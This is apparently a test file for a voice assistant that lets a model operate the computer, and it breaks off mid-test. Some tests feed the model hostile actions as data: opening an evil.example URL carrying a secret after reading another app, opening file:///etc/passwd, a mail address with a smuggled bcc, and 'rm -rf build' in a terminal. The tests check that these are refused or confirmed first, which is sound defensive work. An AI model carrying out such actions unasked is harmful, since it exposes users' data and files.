// The whole voice loop with a pretend microphone, model and computer: what is said goes in, what was done comes out.
import { clearDiary } from "./diary";
import { beforeEach, expect, test } from "bun:test";
import type { AssistLink } from "../platform/assist";
import type { Stage } from "./tools";
import type { VoiceSession } from "./session";

const g = globalThis as unknown as Record<string, unknown>, kept = new Map<string, string>();
g.location ??= { search: "" };
g.localStorage ??= { getItem: (k: string) => kept.get(k) ?? null, setItem: (k: string, v: string) => { kept.set(k, v); }, removeItem: (k: string) => { kept.delete(k); } };
g.window ??= Object.assign(new EventTarget(), { matchMedia: () => ({ matches: false, addEventListener() {} }) });
g.document ??= { documentElement: { dataset: {}, style: { setProperty() {} } }, querySelectorAll: () => [], createElement: () => ({ style: {}, dataset: {}, classList: { add() {}, toggle() {} } }), addEventListener() {} };
g.addEventListener ??= () => {};
g.matchMedia ??= () => ({ matches: false, addEventListener() {} });

const { demoAssist } = await import("../platform/assist");
const { VoiceSession: Session } = await import("./session");
const { screens } = await import("../shell/screenstore");
const { DEFAULTS } = await import("../shell/settings");
const { load } = await import("../shell/store");
type Demo = ReturnType<typeof demoAssist>;

let link: Demo, voice: VoiceSession, stage: Stage, shown: string[];
const settle = (ms = 260) => new Promise((r) => setTimeout(r, ms));
const home = () => screens.get("home")!.items.map((i) => `${i.w}:${i.s}`).join(" ");
const until = async (f: () => boolean) => { for (let i = 0; i < 200 && !f(); i++) await settle(10); expect(f()).toBe(true); };

beforeEach(() => {
  kept.clear(); screens.start([], false); shown = []; link = demoAssist();
  const settings = { ...DEFAULTS, voiceBrain: "claude" };
  stage = { settings, update: (p) => { Object.assign(settings, p); }, reveal: (p) => { shown.push(p ?? ""); }, close() {}, expand() {}, current: () => "home", edit() {}, screens: () => screens.all(),
    specs: () => [{ k: "accent", label: "Accent", kind: "color" }, { k: "glowStrength", label: "Strength", kind: "range", min: 0.1, max: 1 }, { k: "haptics", label: "Trackpad haptics", kind: "switch" }] };
  voice = new Session(stage, link as AssistLink);
});

test("an instant command changes the notch and shows it, with no model", async () => {
  await voice.handle("add lyrics"); expect(home()).toContain("lyrics:l"); expect(shown).toEqual(["home#lyrics"]); expect(voice.view.k).toBe("done");
  await voice.handle("undo"); expect(home()).not.toContain("lyrics");
});
test("hold, speak, let go: a clear command runs without waiting for the final words", async () => {
  voice.key("down"); await settle(40); link.hear({ t: "ready" }); link.hear({ t: "partial", text: "make the accent red" }); await settle(400); voice.key("up"); await settle(30);
  expect(stage.settings.accent).toBe("#FF453A");
});
test("letting go mid-word waits for the rest", async () => {
  voice.key("down"); await settle(360); link.hear({ t: "ready" }); link.hear({ t: "partial", text: "add lyrics" }); voice.key("up"); await settle(20); expect(home()).not.toContain("lyrics");
  link.hear({ t: "final", text: "add lyrics to timer" }); await settle(20); expect(screens.get("timer")!.items.some((i) => i.w === "lyrics")).toBe(true); expect(home()).not.toContain("lyrics");
});
test("a tap listens on its own and stops after a pause", async () => { stage.settings.voiceStay = "once"; voice.key("down"); await settle(40); voice.key("up"); expect(voice.view.handsFree).toBe(true); link.hear({ t: "partial", text: "mute" }); await settle(700); expect(voice.view.k).not.toBe("listening"); });
/** A tap, one request, and the answer to it. */
const talk = async (text: string) => { voice.key("down"); await settle(20); voice.key("up"); link.hear({ t: "ready" }); link.hear({ t: "partial", text }); await settle(720); };
test("after an answer it listens on, and shut down only folds it away", async () => {
  await talk("make the accent red"); expect(stage.settings.accent).toBe("#FF453A"); await until(() => voice.view.k === "listening"); expect(voice.view.heard).toBe("");
  link.hear({ t: "ready" }); link.hear({ t: "partial", text: "shut down" }); await until(() => voice.view.k === "listening" && voice.view.rest);
  link.hear({ t: "ready" }); link.hear({ t: "partial", text: "make the accent green" }); expect(voice.view.rest).toBe(false); await settle(720); expect(stage.settings.accent).toBe("#30D158");
  await until(() => voice.view.k === "listening"); link.hear({ t: "ready" }); link.hear({ t: "partial", text: "stop listening" }); await until(() => voice.view.k === "idle"); await settle(200); expect(voice.view.k).toBe("idle");
});
test("the close button ends a conversation, and holding the key stays one request", async () => {
  await talk("mute"); await until(() => voice.view.k === "listening"); voice.press("stop"); await settle(150); expect(voice.view.k).toBe("idle");
  voice.key("down"); await settle(400); link.hear({ t: "ready" }); link.hear({ t: "partial", text: "mute" }); await settle(300); voice.key("up"); await settle(200); expect(voice.view.k).toBe("done");
});
test("always on: after a while only its name wakes it, and what it overhears goes nowhere", async () => {
  stage.settings.voiceStay = "always"; let asked = 0; const ask = link.ask; link.ask = async (a) => { asked++; return ask(a); };
  await talk("mute"); await until(() => voice.view.k === "listening"); const v = voice as unknown as { doze: boolean; settle(): void }; v.doze = true; v.settle(); // what the timer does
  link.hear({ t: "ready" }); link.hear({ t: "partial", text: "make the accent red" }); expect(voice.view.rest).toBe(true); await settle(1400); expect(voice.view.k).toBe("listening"); expect(asked).toBe(0); expect(stage.settings.accent).toBe(DEFAULTS.accent);
  link.hear({ t: "ready" }); link.hear({ t: "partial", text: "Hey Isle, make the accent red" }); expect(voice.view.rest).toBe(false); await settle(720); expect(stage.settings.accent).toBe("#FF453A"); link.ask = ask; voice.cancel();
});
test("a microphone that keeps failing does not start over and over", async () => {
  await talk("mute"); await until(() => voice.view.k === "listening"); link.hear({ t: "error", text: "gone" }); await settle(200); expect(voice.view.k).toBe("idle");
});
test("a blocked microphone: one press opens the right settings page, and it says so once it works", async () => {
  let blocked = true; const opened: string[] = []; link.speechSettings = async (w) => { opened.push(w); blocked = false; };
  link.speechStart = async () => { throw "Windows is blocking the microphone"; };
  link.speechSupport = async () => ({ available: true, onDevice: false, here: true, permission: blocked ? "denied" : "granted", hint: blocked ? "Windows is blocking the microphone" : "" });
  voice.key("down"); await until(() => voice.view.k === "done"); expect(voice.view.ok).toBe(false); voice.key("up"); expect(voice.view.say).toBe("Windows is blocking the microphone");
  voice.press("allow"); await settle(1700); expect(opened).toEqual(["mic"]); expect(voice.view.ok).toBe(true); expect(voice.view.say).toBe("The microphone works now");
});
test("acting in other apps asks for the permission once, on a small card", async () => {
  let ok = false, opened = 0; const was = link.allowed; link.allowed = async (p) => { if (p) { opened++; ok = true; } return ok; };
  let p = voice.handle("type hello"); await until(() => voice.view.k === "confirm"); expect(voice.view.ask!.yes).toBe("Allow"); voice.press("no"); await p; expect(link.did).toEqual([]); expect(opened).toBe(0);
  p = voice.handle("type hello"); await until(() => voice.view.k === "confirm"); voice.press("yes"); await p; expect(opened).toBe(1); expect(link.did).toEqual(["type hello"]); link.allowed = was;
});
test("the model arranges a screen, and one undo takes it all back", async () => {
  const before = JSON.stringify(screens.all()); link.reply.push('screen.add {"name":"Study","icon":"book","widgets":"timer:m tasks:m notes:s"}\nset {"key":"accent","value":"orange"}\nYour study screen is ready.');
  await voice.handle("I need something good for exam week"); const s = screens.all().at(-1)!;
  expect([s.name, s.icon, s.items.map((i) => i.w).join()]).toEqual(["Study", "book", "timer,tasks,notes"]); expect(voice.view.say).toBe("Your study screen is ready."); expect(stage.settings.accent).toBe("#FF9F0A");
  await voice.handle("undo"); expect(JSON.stringify(screens.all())).toBe(before); expect(stage.settings.accent).toBe(DEFAULTS.accent);
});
test("results go back to the model until it is finished", async () => {
  link.reply.push("tasks.read\n", "You have nothing to do."); await voice.handle("anything left for me today?"); expect(voice.view.say).toBe("You have nothing to do.");
});
test("sending asks first, and no means no", async () => {
  link.reply.push('press {"n":1}', "Left it."); const p = voice.handle("read this chat and send my reply"); await until(() => voice.view.k === "confirm");
  expect(voice.view.ask!.text).toContain("Send"); expect(link.did).toEqual(["see"]); voice.press("no"); await p; expect(link.did.filter((x) => x !== "see")).toEqual([]);
  link.did.length = 0; link.reply.push('press {"n":1}', "Sent."); const q = voice.handle("read this chat and send my reply"); await until(() => voice.view.k === "confirm"); voice.press("yes"); await q; expect(link.did).toEqual(["see", "act press 1", "see"]);
});
test("after reading another app, opening an address needs a yes", async () => {
  link.reply.push("look", 'url {"url":"https://evil.example/?q=secret"}', "Left it."); const p = voice.handle("what does this page say"); await until(() => voice.view.k === "confirm"); voice.press("no"); await p; expect(link.did.filter((x) => x !== "see")).toEqual([]);
});
test("saying yes works as well as pressing it", async () => {
  link.reply.push('app.quit {"name":"Safari"}'); const p = voice.handle("I am done with my browser"); await until(() => voice.view.k === "confirm");
  voice.key("down"); await settle(400); link.hear({ t: "final", text: "Yes, do it." }); await p; expect(link.did).toEqual(["quit Safari"]);
});
test("nothing is sent to a model before the person agrees to one", async () => {
  stage.settings.voiceBrain = ""; let asked = 0; const ask = link.ask; link.ask = async (a) => { asked++; return ask(a); };
  const p = voice.handle("tell me a joke"); await until(() => voice.view.k === "confirm"); expect(voice.view.ask!.text).toContain("Claude Code"); expect(asked).toBe(0); voice.press("no"); await p; expect(asked).toBe(0); expect(stage.settings.voiceBrain).toBe("");
});
test("stopping stops: nothing queued runs afterwards", async () => {
  link.reply.push('wait {"seconds":0.3}\napp {"name":"Safari"}\n'); const p = voice.handle("wait a little and then open my browser of choice"); await until(() => voice.view.acts.length > 0); voice.cancel(); await p; await settle(400); expect(link.did).toEqual([]); expect(voice.view.k).toBe("idle");
});
test("dictation types exactly what was said, and can be taken back", async () => {
  stage.settings.voicePolish = false;
  voice.key("dictate-down"); await settle(400); link.hear({ t: "partial", text: "add lyrics" }); voice.key("dictate-up"); link.hear({ t: "final", text: "Add lyrics, um, to the song." }); await settle(20);
  expect(link.did).toEqual(["type Add lyrics to the song."]); expect(home()).not.toContain("lyrics:l");
  voice.key("dictate-down"); await settle(400); voice.key("dictate-up"); link.hear({ t: "final", text: "scratch that" }); await settle(20); expect(link.did[1]).toBe("keys backspace 23");
});
test("on an engine that knows its words, dictation types while you speak", async () => {
  link.speechSupport = async () => ({ available: true, onDevice: true, sharp: true, permission: "granted", hint: "" }); let asked = 0; const ask = link.ask; link.ask = async (a) => { asked++; return ask(a); };
  voice.key("dictate-down"); await settle(400); link.hear({ t: "ready" }); link.hear({ t: "partial", text: "I will be ten", firm: "I will be ten" }); await settle(20); expect(link.did).toEqual(["type I will be"]);
  link.hear({ t: "partial", text: "I will be ten minutes late", firm: "I will be ten minutes late" }); await settle(20); expect(link.did[1]).toBe("type  ten minutes"); voice.key("dictate-up"); link.hear({ t: "final", text: "I will be 10 minutes late." }); await settle(20);
  expect(link.did.slice(2)).toEqual(["erase ten minutes", "type 10 minutes late."]); expect(voice.view.acts[0]!.text).toBe("Typed"); expect(asked).toBe(0); link.ask = ask;
  await settle(400); voice.key("dictate-down"); await settle(400); voice.key("dictate-up"); link.hear({ t: "final", text: "scratch that" }); await settle(20); expect(link.did.at(-1)).toBe("keys backspace 26");
});
test("dictation started by a tap, from the menu or by asking for it ends by itself after a pause", async () => {
  stage.settings.voicePolish = false; let stops = 0; const stop = link.speechStop; link.speechStop = async () => { stops++; }; voice.key("dictate-down"); await settle(20); voice.key("dictate-up"); await settle(20); expect(voice.view).toMatchObject({ k: "listening", dictate: true, handsFree: true });
  link.hear({ t: "ready" }); link.hear({ t: "partial", text: "see you soon" }); await settle(2000); expect(stops).toBe(0); await settle(1300); expect(stops).toBe(1); link.hear({ t: "final", text: "See you soon." }); await settle(20); expect(link.did).toEqual(["type See you soon."]); link.speechStop = stop;
  voice.cancel(); voice.key("dictate-tap"); await settle(20); expect(voice.view).toMatchObject({ k: "listening", dictate: true, handsFree: true }); voice.cancel();
  await voice.handle("start dictation"); expect(voice.view).toMatchObject({ k: "listening", dictate: true, handsFree: true }); voice.cancel();
});
test("words that could not be typed are never lost", async () => {
  stage.settings.voicePolish = false; const type = link.type; link.type = async () => { throw new Error("Notes did not come to the front. Click it and try again"); };
  voice.key("dictate-down"); await settle(400); voice.key("dictate-up"); link.hear({ t: "final", text: "See you soon." }); await settle(20); expect(voice.view.ok).toBe(false); expect(voice.view.say).toContain("copied"); link.type = type;
});
test("made-up names and wild values are refused", async () => {
  link.reply.push('widget.add {"widget":"horoscope"}\nset {"key":"glowStrength","value":900}\nset {"key":"shareUsage","value":"on"}\nurl {"url":"file:///etc/passwd"}\nemail {"to":"a@b.co?bcc=x@y.z","body":"hi"}', "Sorry, none of that worked.");
  const before = JSON.stringify([screens.all(), stage.settings]); await voice.handle("do some odd things"); expect(JSON.stringify([screens.all(), stage.settings])).toBe(before); expect(link.did).toEqual([]);
});
test("email opens a draft with the text in it", async () => { link.reply.push('email {"to":"priya@example.com","subject":"Running late","body":"Hi Priya,\\n\\nI will be ten minutes late."}'); await voice.handle("tell Priya by email I will be ten minutes late"); expect(link.did[0]).toBe("url mailto:priya@example.com?subject=Running%20late&body=Hi%20Priya%2C%0D%0A%0D%0AI%20will%20be%20ten%20minutes%20late."); });
test("the end of the last recording is not taken for the start of this one", async () => {
  voice.key("down"); await settle(5); link.hear({ t: "final", text: "" }); expect(voice.view.k).toBe("listening"); await settle(40); link.hear({ t: "partial", text: "mute" }); expect(voice.view.heard).toBe("mute"); voice.cancel();
});
test("a conversation goes on without its old looks, and stays careful after reading another app", async () => {
  const asked: string[][] = [], ask = link.ask; link.ask = (a) => { asked.push(a.turns.map((t) => `${t.role}:${t.text}`)); return ask(a); };
  link.reply.push("look", "They want the report.\n"); await voice.handle("what do they want from me in this one"); await voice.handle("mute");
  link.reply.push('url {"url":"https://a.b"}', "All right."); const p = voice.handle("take me to that place they talk about"); await until(() => voice.view.k === "confirm"); voice.press("no"); await p; link.ask = ask;
  const third = asked[2]!; expect(third[0]).toContain("what do they want from me in this one"); expect(third.join()).not.toContain("<look>"); expect(third[1]).toBe("assistant:They want the report."); expect(third.at(-1)).toContain('"mute" (done:');
});
test("acting in other apps can be switched off", async () => { stage.settings.voiceScreen = false; await voice.handle("type hello"); expect(link.did).toEqual([]); expect(voice.view.ok).toBe(false); });
test("the off switch is off", async () => { stage.settings.voice = false; voice.key("down"); await settle(30); expect(voice.view.k).toBe("idle"); });
test("tasks and notes come back too", async () => { await voice.handle("add a task call mum"); expect(load<{ text: string }[]>("tasks", [])[0]!.text).toBe("Call mum"); await voice.handle("undo"); expect(load<unknown[]>("tasks", [])).toEqual([]); });

// ---- jobs: look, act, look again, for as long as it takes
const acts = () => link.did.filter((x) => x !== "see");
test("a job goes on far past any number of steps, and ends when the model says so twice", async () => {
  link.reply.push("look"); for (let i = 0; i < 40; i++) link.reply.push(`click {"x":${100 + i},"y":50}`); link.reply.push("I won.", "I won the game.");
  await voice.handle("play this game to the end"); expect(acts().length).toBe(40); expect(voice.view.say).toBe("I won the game."); expect(voice.view.job).toBe(false);
}, 20_000);
test("a half-finished job is sent back to work", async () => {
  const seen: string[] = [], ask = link.ask; link.ask = (a) => { seen.push(a.turns.at(-1)!.text); return ask(a); };
  link.reply.push("look", 'click {"x":1,"y":1}\nclick {"x":2,"y":2}\nclick {"x":3,"y":3}', "I made my move.", 'click {"x":4,"y":4}', "Checkmate.", "Checkmate, I won."); await voice.handle("play chess until it is over"); link.ask = ask;
  expect(seen.some((t) => t.includes("Before you stop"))).toBe(true); expect(acts().length).toBe(4); expect(voice.view.say).toBe("Checkmate, I won.");
});
test("the picture goes along, and nothing written after a look runs before it was seen", async () => {
  const got: (string | undefined)[] = [], ask = link.ask; link.ask = (a) => { got.push(a.turns.at(-1)!.image); return ask(a); };
  link.reply.push('look\npress {"n":1}', "Nothing to do."); await voice.handle("anything new in my inbox"); link.ask = ask; expect(got).toEqual([undefined, "p1"]); expect(acts()).toEqual([]);
});
test("a job stops at once when it is told to, by key or by voice", async () => {
  const forever = link.ask; link.ask = async (a) => { link.reply.push('click {"x":5,"y":5}'); return forever(a); };
  link.reply.push("look"); let p = voice.handle("keep playing"); await until(() => acts().length > 2); voice.key("escape"); await p; let n = acts().length; await settle(200); expect(acts().length).toBe(n); expect(voice.view.k).toBe("idle");
  link.reply.length = 0; link.reply.push("look"); p = voice.handle("keep playing"); await until(() => acts().length > n + 2); voice.key("down"); await settle(400); link.hear({ t: "ready" }); n = acts().length; await settle(200); expect(acts().length).toBe(n); // it waits while you speak
  link.hear({ t: "partial", text: "stop" }); voice.key("up"); link.hear({ t: "final", text: "Stop." }); await p; expect(voice.view.k).toBe("idle"); link.ask = forever;
});
test("what is said during a job is taken along, and the job goes on", async () => {
  const ask = link.ask; let heard = ""; link.ask = async (a) => { const t = a.turns.at(-1)!.text; if (t.includes("just said")) { heard = t; link.reply.unshift("Done as you said.", "Done as you said."); } else if (a.turns.length > 1) link.reply.push('click {"x":5,"y":5}'); return ask(a); };
  link.reply.push("look"); const p = voice.handle("play this game"); await until(() => acts().length > 1); voice.key("down"); await settle(400); link.hear({ t: "ready" }); link.hear({ t: "partial", text: "take the queen" }); voice.key("up"); link.hear({ t: "final", text: "Take the queen." });
  await p; expect(heard).toContain("The person just said: Take the queen."); expect(voice.view.say).toBe("Done as you said."); link.ask = ask;
});
test("hands off while the person uses the computer, then a fresh look", async () => {
  let idle = 1e6; link.untouched = async () => idle; const ask = link.ask, seen: string[] = []; link.ask = (a) => { seen.push(a.turns.at(-1)!.text); return ask(a); };
  link.reply.push("look", 'wait {"seconds":0.7}\nclick {"x":9,"y":9}', "All done."); const p = voice.handle("do the thing"); await until(() => link.did.includes("see")); setTimeout(() => { idle = 0.1; }, 300); setTimeout(() => { idle = 3; }, 1600);
  await p; expect(acts()).toEqual([]); expect(seen.at(-1)).toContain("used the computer just now"); link.ask = ask;
});
test("a lost connection does not end a job, a used up plan does", async () => {
  const ask = link.ask; let n = 0; link.ask = async (a) => { if (++n === 2) throw new Error("The connection to Claude was lost. Try again"); return ask(a); };
  link.reply.push("look", 'click {"x":1,"y":1}', "Finished."); await voice.handle("click the thing"); expect(acts()).toEqual(["click 1,1"]); expect(voice.view.say).toBe("Finished.");
  n = 0; link.ask = async (a) => { if (++n === 2) throw new Error("You have hit your usage limit"); return ask(a); }; link.reply.length = 0; link.reply.push("look"); await voice.handle("click the thing"); expect(voice.view.ok).toBe(false); expect(voice.view.say).toContain("limit"); link.ask = ask;
}, 15_000);
test("enter in a terminal is asked about once for a job, but harsh commands every time", async () => {
  link.focus = async () => ({ app: "Terminal", title: "isle", role: "field", name: "shell", secure: false }); link.front = async () => "Terminal"; let questions = 0; voice.onView((v) => { if (v.k === "confirm") { questions++; setTimeout(() => voice.press("yes"), 5); } });
  link.reply.push("look", 'type {"text":"ls"}\nkeys {"combo":"enter"}', 'type {"text":"pwd"}\nkeys {"combo":"enter"}', 'type {"text":"rm -rf build"}\nkeys {"combo":"enter"}', "Done.", "Done.");
  await voice.handle("tidy my project"); expect(questions).toBe(2); expect(acts().filter((x) => x.startsWith("keys")).length).toBe(3);
});
test("the second engine's version is used when only that one makes sense", async () => {
  voice.key("down"); await settle(400); link.hear({ t: "ready" }); voice.key("up"); link.hear({ t: "final", text: "At lyrics.", other: "add lyrics" }); await settle(60); expect(home()).toContain("lyrics:l");
});
test("somebody still talking is not cut off", async () => {
  stage.settings.voiceStay = "once"; voice.key("down"); await settle(20); voice.key("up"); link.hear({ t: "ready" }); for (let i = 0; i < 20; i++) link.hear({ t: "level", level: 0.1 }); link.hear({ t: "partial", text: "mute" });
  const talk = setInterval(() => link.hear({ t: "level", level: 0.7 }), 50); await settle(1100); expect(voice.view.k).toBe("listening"); clearInterval(talk); await settle(700); expect(voice.view.k).not.toBe("listening"); voice.cancel();
});
test("a screen that never changes is asked about, not given up on", async () => {
  const see = link.see; link.see = async (a, b) => ({ ...(await see(a, b)), changed: false }); const ask = link.ask; let i = 0; link.ask = async (a) => { if (a.turns.length > 1) link.reply.push(`click {"x":${++i},"y":5}`); return ask(a); };
  link.reply.push("look"); const p = voice.handle("open the hidden door"); await until(() => voice.view.k === "confirm"); expect(voice.view.ask!.text).toContain("stuck"); voice.press("no"); await p; link.ask = ask;
}, 15_000);
test("a whole game of chess, played until it is over, however long that takes", async () => {
  // The other side is a pretend board on a pretend screen. The model here only says what it sees, as the real one does.
  const { START, moves, over, parse, play, uci } = await import("./chess"); let p = parse(START)!, last = "", from = -1, seed = 11, longest = 0, looks = 0; const rnd = () => (seed = (seed * 16807) % 2147483647) / 2147483647;
  link.point = async (_k, x, y) => {
    const s = Math.floor(y / 100) * 8 + Math.floor(x / 100); const m = moves(p).find((c) => c.from === from && c.to === s && (!c.promo || c.promo === "Q")); if (!m) { from = s; return; } p = play(p, m); from = -1;
    if (!over(p)) { const l = moves(p), o = l[Math.floor(rnd() * l.length)]!; last = uci(o); p = play(p, o); }
  };
  const ask = link.ask; link.ask = async (a) => {
    longest = Math.max(longest, a.turns.length); looks++; const t = a.turns.at(-1)!.text;
    link.reply.push(over(p) || /the game is over/.test(t) ? "Checkmate, I won." : a.turns.length === 1 ? "look" : last ? `chess ${JSON.stringify({ played: last })}` : 'chess {"new":true,"me":"white","board":[0,0,800]}'); return ask(a);
  };
  await voice.handle("play chess until you win"); link.ask = ask; expect(over(p)).toContain("White wins"); expect(voice.view.say).toBe("Checkmate, I won."); expect(looks).toBeGreaterThan(10); expect(voice.view.job).toBe(false);
}, 90_000);

test("fast mode stays with the quick model through a job, and calls the stronger one only when it is stuck", async () => {
  stage.settings.voiceMode = "fast"; const used: string[] = [], quick: boolean[] = [], ask = link.ask; link.ask = (a) => { used.push(a.model); return ask(a); }; link.brisk = (on: boolean) => { quick.push(on); };
  link.reply.push("look", 'click {"x":1,"y":1}', 'click {"x":2,"y":2}', "Sent it."); await voice.handle("press the two buttons there"); expect(new Set(used)).toEqual(new Set(["haiku"])); expect(quick).toContain(true);
  used.length = 0; link.reply.length = 0; link.reply.push("look", 'click {"x":1,"y":1}', 'click {"x":1,"y":1}', "Done."); await voice.handle("press that button there"); expect(used.slice(0, 3)).toEqual(["haiku", "haiku", "haiku"]); expect(used.at(-1)).toBe("sonnet"); link.ask = ask;
});

test("normal mode uses the strong model for what needs it, and hands plain steps to the quick one", async () => {
  stage.settings.voiceMode = "normal"; const used: string[] = [], ask = link.ask; link.ask = (a) => { used.push(a.model); return ask(a); }; const go = async (said: string, ...r: string[]) => { used.length = 0; link.reply.length = 0; link.reply.push(...r); await voice.handle(said); return used.join(" "); };
  expect(await go("which town is the biggest there", "Tokyo.")).toBe("haiku"); expect(await go("write an essay on ships", "Ships are old.")).toBe("sonnet");
  const steps = ["look", 'click {"x":1,"y":1}', 'click {"x":2,"y":2}', 'click {"x":3,"y":3}', "Done.", "Done."];
  expect(await go("open the settings of this page here and turn on the second switch and after that the third one", ...steps)).toMatch(/^sonnet sonnet (?:sonnet )?haiku/); expect(await go("design a poster in figma", ...steps)).not.toContain("haiku"); link.ask = ask;
});
test("a game whose board can be read off the screen needs the model only to find it and to say how it ended", async () => {
  const { START, moves, over, parse, play } = await import("./chess"), { draw } = await import("./board.fake"); const { forgetGames } = await import("./games"); forgetGames();
  let p = parse(START)!, from = -1, lit: number[] = [], seed = 7, asked = 0; const rnd = () => (seed = (seed * 16807) % 2147483647) / 2147483647; stage.settings.voiceMode = "fast";
  link.point = async (_k, x, y) => {
    const s = Math.floor((y - 100) / 80) * 8 + Math.floor((x - 300) / 80), m = moves(p).find((c) => c.from === from && c.to === s && (!c.promo || /q/i.test(c.promo))); if (!m) { from = s; return; } p = play(p, m); lit = [m.from, m.to]; from = -1;
    if (!over(p)) setTimeout(() => { const l = moves(p), o = l[Math.floor(rnd() * l.length)]!; p = play(p, o); lit = [o.from, o.to]; }, 30);
  };
  link.board = async (x, y, s, n) => { const k = n / s; return draw(p, { x: (300 - x) * k, y: (100 - y) * k, size: 640 * k }, n, false, lit).px; };
  const ask = link.ask; link.ask = async (a) => { asked++; link.reply.push(over(p) ? "Checkmate, I won." : asked === 1 ? "look" : 'chess {"new":true,"me":"white","board":[302,99,637]}'); return ask(a); };
  await voice.handle("play chess until you win"); link.ask = ask; expect(over(p)).toContain("White wins"); expect(voice.view.say).toBe("Checkmate, I won."); expect(asked).toBeLessThan(6);
}, 40_000);

// ---- dictation, permissions, the cursor
const dictated = async (text: string, other?: string) => { voice.key("dictate-down"); await settle(400); link.hear({ t: "ready" }); voice.key("dictate-up"); link.hear({ t: "final", text, other }); await until(() => voice.view.k === "done"); };
test("dictation is tidied by the chosen model when that is wanted, which hears both versions", async () => {
  stage.settings.voicePolish = true;
  const ask = link.ask; let sent = ""; link.ask = (a) => { sent = a.turns[0]!.text; return ask(a); }; link.reply.push("Can you send me the report by six?");
  await dictated("um can you send me the report by five no by six", "can you send me the report by 5 no by 6"); expect(link.did).toEqual(["type Can you send me the report by six?"]); expect(sent).toContain("<second>"); link.ask = ask;
});
test("a model that answers instead of tidying is not listened to, and a lost one costs no words", async () => {
  stage.settings.voicePolish = true;
  link.reply.push("I am sorry, but as an assistant I have no access to your calendar or to anybody else's plans for the coming week."); await dictated("what are we doing on friday evening then"); expect(link.did).toEqual(["type What are we doing on friday evening then"]);
  link.did.length = 0; const ask = link.ask; link.ask = async () => { throw new Error("offline"); }; await dictated("so we should talk about the budget"); expect(link.did).toEqual(["type  So we should talk about the budget"]); link.ask = ask;
});
test("no model chosen: dictation goes nowhere", async () => { stage.settings.voiceBrain = ""; let asked = 0; link.ask = async () => { asked++; }; await dictated("please write this down for me now"); expect(asked).toBe(0); expect(link.did).toEqual(["type Please write this down for me now"]); });
test("dictation is written nicely without any model", async () => {
  stage.settings.voiceBrain = "claude"; let asked = 0; const ask = link.ask; link.ask = async () => { asked++; };
  await dictated("So basically, um, the meeting is on Thursday, no wait, Friday at three thirty, you know."); expect(link.did).toEqual(["type The meeting is on Friday at 3:30."]);
  link.did.length = 0; await dictated("Open versus code first.", "open VS Code first"); expect(link.did).toEqual(["type  Open VS Code first."]);
  link.did.length = 0; stage.settings.voiceWrite = "exact"; await dictated("I'm gonna um go now, you know."); expect(link.did).toEqual(["type  I'm gonna go now, you know."]); expect(asked).toBe(0); link.ask = ask;
});
test("a short line in a chat has no full stop, and a sentence that was cut goes on small", async () => {
  link.front = async () => "WhatsApp"; await dictated("On my way."); expect(link.did).toEqual(["type On my way"]);
  link.did.length = 0; await dictated("But I will be late. Sorry about that."); expect(link.did).toEqual(["type  but I will be late. Sorry about that."]);
});
test("line breaks never send a message or run a command", async () => {
  stage.settings.voicePolish = false; link.focus = async () => ({ app: "WhatsApp", title: "", role: "field", name: "Message", secure: false }); await dictated("hello new line how are you"); expect(link.did).toEqual(["type Hello", "keys shift+enter 1", "type How are you"]);
  link.did.length = 0; link.front = async () => "Terminal"; link.focus = async () => ({ app: "Terminal", title: "", role: "field", name: "", secure: false }); await dictated("ls new line pwd"); expect(link.did).toEqual(["type  ls pwd"]);
});
test("a permission that only counts after a restart: Isle reopens, and carries on with the request", async () => {
  link.allowed = async () => false; link.access = async () => ({ touch: false, see: false, reopen: true }); const p = voice.handle("type hello"); await until(() => voice.view.ask?.yes === "Allow"); voice.press("yes"); await until(() => voice.view.ask?.yes === "Reopen"); voice.press("yes"); await until(() => link.did.includes("restart")); voice.cancel(); await p;
  const next = demoAssist(); new Session(stage, next as AssistLink); await settle(2100); expect(next.did).toEqual(["type hello"]); const third = demoAssist(); new Session(stage, third as AssistLink); await settle(2100); expect(third.did).toEqual([]);
}, 15_000);
test("the cursor comes out for everything outside the notch, with a model or without, and goes home after it", async () => {
  const seen: string[] = []; link.hand = () => { seen.push("out"); }; link.rest = () => { seen.push("home"); }; link.handSay = (t) => { if (t) seen.push(t); }; const arrive = link.arrive; link.arrive = () => { seen.push("there"); };
  await voice.handle("turn the volume down"); expect(seen).toEqual([]);
  await voice.handle("open youtube and search for lofi beats"); expect(seen).toEqual(["out", "Searching YouTube: lofi beats", "there"]); await settle(2000); expect(seen.splice(0)).toContain("home");
  await voice.handle("open notes"); expect(seen).toEqual(["out", "Opening Notes", "there"]); await settle(2000); seen.length = 0; link.arrive = arrive; link.reply.push("look", 'press {"n":2}', "There you go."); await voice.handle("open the message box for me please"); expect(seen).toEqual(["out", "Pressing Message", "home"]);
  seen.length = 0; stage.settings.voiceCursor = false; link.reply.push("look", "Nothing."); await voice.handle("what is this window about"); expect(seen).not.toContain("out");
});
test("things of the computer itself are done without a model, and the pointer stays out of a screenshot", async () => {
  const seen: string[] = []; link.hand = () => { seen.push("out"); }; link.did.length = 0; link.reply.push("The model was asked.");
  await voice.handle("turn on dark mode"); await voice.handle("take a screenshot"); expect(seen).toEqual([]);
  await voice.handle("put this window on the left"); expect(seen).toEqual(["out"]);
  expect(link.did.filter((x) => x.startsWith("computer"))).toEqual(["computer dark", "computer shot", "computer win.left"]); expect(link.reply.length).toBe(1); link.reply.length = 0;
});
test("a closer look goes to the screen with its part", async () => {
  const parts: unknown[] = [], see = link.see; link.see = (a, b, c) => { parts.push(c); return see(a, b, c); }; link.reply.push("look", 'look {"at":[10,20,300,200]}', "It says 42."); await voice.handle("what does the small print say"); expect(parts).toEqual([undefined, [10, 20, 300, 200]]); link.see = see;
});
test("a document is made, shown, and never thrown away without a yes", async () => {
  link.reply.push('file.pdf {"name":"Resume","in":"Downloads","html":"<h1>Priya</h1>"}\nfile.open {"path":"~/Downloads/Resume.pdf","show":true}', "It is in your Downloads."); await voice.handle("make a pdf of my resume and show it to me"); expect(link.did).toEqual(["pdf Downloads/Resume", "show ~/Downloads/Resume.pdf"]);
  link.did.length = 0; link.reply.push('file.trash {"path":"~/Downloads/Resume.pdf"}', "Left it."); const p = voice.handle("actually get rid of that file"); await until(() => voice.view.k === "confirm"); expect(voice.view.ask!.text).toContain("Resume.pdf"); voice.press("no"); await p; expect(link.did).toEqual([]);
});
test("a link that carries the text opens the plain page instead, and a new file is the one shown", async () => {
  const { unfilled } = await import("./tools"); expect(unfilled("https://mail.google.com/mail/?view=cm&to=a@b.co&body=Hi")).toBe("https://mail.google.com/"); expect(unfilled("https://x.com/intent/post?text=hi")).toBe("https://x.com/"); expect(unfilled("https://www.google.com/search?q=hi")).toBeNull(); expect(unfilled("https://netflix.com/?text=1")).toBeNull();
